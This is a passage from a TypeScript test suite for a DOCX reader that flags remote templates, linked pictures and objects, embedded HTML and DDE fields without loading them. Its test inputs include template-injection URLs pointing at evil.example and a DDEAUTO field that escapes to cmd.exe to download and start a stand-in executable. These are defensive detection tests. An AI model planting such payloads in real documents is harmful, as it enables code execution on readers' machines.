		);
		files[ 'word/_rels/settings.xml.rels' ] = strToU8(
			`<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">${ link(
				'attachedTemplate',
				target
			) }</Relationships>`
		);
		return notices( readDocx( zipSync( files ) ) );
	};
	for ( const target of [
		'https://evil.example/t.dotm',
		'http://good.example@evil.example/t.dotm',
		'\\\\evil.example\\share\\t.dotm',
		'file://evil.example/share/t.dotm',
		'file:///%5C%5Cevil.example/share/t.dotm',
	] ) {
		const [ { severity, message }, ...more ] = settings( target );
		assert.equal( severity, 'preserved' );
		assert.match( message, /template \(evil\.example\)/ );
		assert.deepEqual( more, [] );
	}
	assert.deepEqual( settings( 'file:///C:\\Templates\\t.dot' ), [] );

	const { fetch } = globalThis;
	globalThis.fetch = () => assert.fail( 'loads something' );
	try {
		const doc = read(
			paragraph(
				'<w:hyperlink r:id="h">' +
					run( 'b' ) +
					'</w:hyperlink><w:r><w:drawing><a:blip r:link="p"/></w:drawing></w:r>'
			),
			{
				relationships:
					link( 'hyperlink', 'https://fine.example/', 'h' ) +
					link( 'image', 'https://pictures.example/a.png', 'p' ) +
					link( 'oleObject', 'https://data.example/a.xlsx', 'o' ),
			}
		);
		const [ { message, count }, ...more ] = notices( doc );
		assert.deepEqual( more, [] );
		assert.equal( count, 2 );
		assert.match( message, /picture \(pictures\.example\)/ );
		assert.match( message, /object \(data\.example\)/ );
		assert.match( message, /placeholder/ );
		assert.doesNotMatch( message, /fine\.example/ );
	} finally {
		globalThis.fetch = fetch;
	}
	// A file with ordinary links only has no notice.
	assert.deepEqual(
		notices(
			read( paragraph( run( 'a' ) ), {
				relationships: link( 'hyperlink', 'https://fine.example/' ),
			} )
		),
		[]
	);
	// A file inside this one has a notice of its own.
	const inner = buildDocx( {
		body: paragraph( run( 'inner' ) ),
		relationships: link( 'frame', 'https://inner.example/' ),
	} );
	const files = unzipSync(
		buildDocx( {
			body: '<w:altChunk r:id="c"/>',
			relationships:
				`<Relationship Id="c" Type="${ OFFICE }/aFChunk" Target="inner.docx"/>` +
				link( 'frame', 'https://outer.example/' ),
		} )
	);
	files[ 'word/inner.docx' ] = inner;
	assert.deepEqual(
		notices( readDocx( zipSync( files ) ) )
			.map( ( { message } ) => /\w+\.example/.exec( message )![ 0 ] )
			.sort(),
		[ 'inner.example', 'outer.example' ]
	);
} );

test( 'an embedded web page is read in one go, however it is damaged', () => {
	const page = ( html: string ) => {
		const files = unzipSync(
			buildDocx( {
				body: '<w:altChunk r:id="c"/>',
				relationships:
					'<Relationship Id="c" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/aFChunk" Target="c.html"/>',
			} )
		);
		files[ 'word/c.html' ] = strToU8( `<html>${ html }` );
		return readDocx( zipSync( files ) );
	};
	for ( const part of [ '<img ', '<ab', '<a "', '<svg ', '<head ' ] ) {
		const start = Date.now();
		page( part.repeat( 300000 / part.length ) );
		// It took minutes when every `<` was searched to the end again.
		assert.ok( Date.now() - start < 5000, part );
	}
	assert.deepEqual( texts( page( 'a < b <i>c</i> <b "d' ), 'accept' ), [
		'p a < b c <b "d',
	] );
	// Text below very many elements is kept.
	assert.deepEqual(
		texts( page( `${ '<div>'.repeat( 5000 ) }deep` ), 'accept' ),
		[ 'p deep' ]
	);
	const doc = page(
		'<link href="http://css.example/a.css"><img src="http://img.example/b.png"><a href="http://fine.example/">c</a>'
	);
	const { message } = doc.losses.find(
		( { code } ) => code === 'external-content'
	)!;
	assert.match( message, /css\.example/ );
	assert.match( message, /img\.example/ );
	assert.doesNotMatch( message, /fine\.example/ );
} );

test( 'names the program a DDE field starts', () => {
	const notice = ( body: string ) =>
		read( body ).losses.find( ( { code } ) => code === 'external-content' )
			?.message;
	const instruction = ( text: string ) =>
		`<w:r><w:instrText xml:space="preserve">${ text }</w:instrText></w:r>`;
	const program = ( code: string ) =>
		/program \((.*?)\)/.exec(
			notice( paragraph( field( code, run( 'old' ) ) ) ) ?? ''
		)?.[ 1 ];
	assert.equal( program( 'DDEAUTO excel "C:\\\\a.xlsx" "Sheet1"' ), 'excel' );
	assert.equal( program( 'dde Excel "C:\\\\a.xlsx"' ), 'Excel' );
	assert.equal(
		program(
			'DDEAUTO "C:\\\\Office\\\\MSWord.exe\\\\..\\\\..\\\\System32\\\\cmd.exe /k start http://x.example/a.exe" "x"'
		),
		'cmd.exe'
	);
	assert.equal( program( 'DDEAUTO' ), 'an unknown program' );
	// The name split over several runs, or made by another field.
	const split = ( ...parts: string[] ) =>
		notice(
			paragraph(
				fieldChar( 'begin' ) + parts.join( '' ) + fieldChar( 'end' )
			)
		);
	assert.match(
		split(
			instruction( ' DDE' ),
			instruction( 'AUTO c' ),
			instruction( 'alc "x"' )
		)!,
		/a link to another program \(calc\)/
	);
	assert.match(
		split(
			instruction( 'DDEAUTO ' ),
			fieldChar( 'begin' ),
			instruction( 'QUOTE 99 109 100' ),
			fieldChar( 'end' )
		)!,
		/an unknown program/
	);
	const both = notice(
		paragraph( field( 'DDE excel "\\\\\\\\evil.example\\\\a.xlsx"', '' ) ) +
			paragraph( `<w:fldSimple w:instr="DDEAUTO winword x"/>` )
	)!;
	assert.match( both, /2 links to other programs \(excel, winword\)/ );
	assert.match( both, /a linked object \(evil\.example\)/ );
	assert.equal( program( 'DATE' ), undefined );
} );
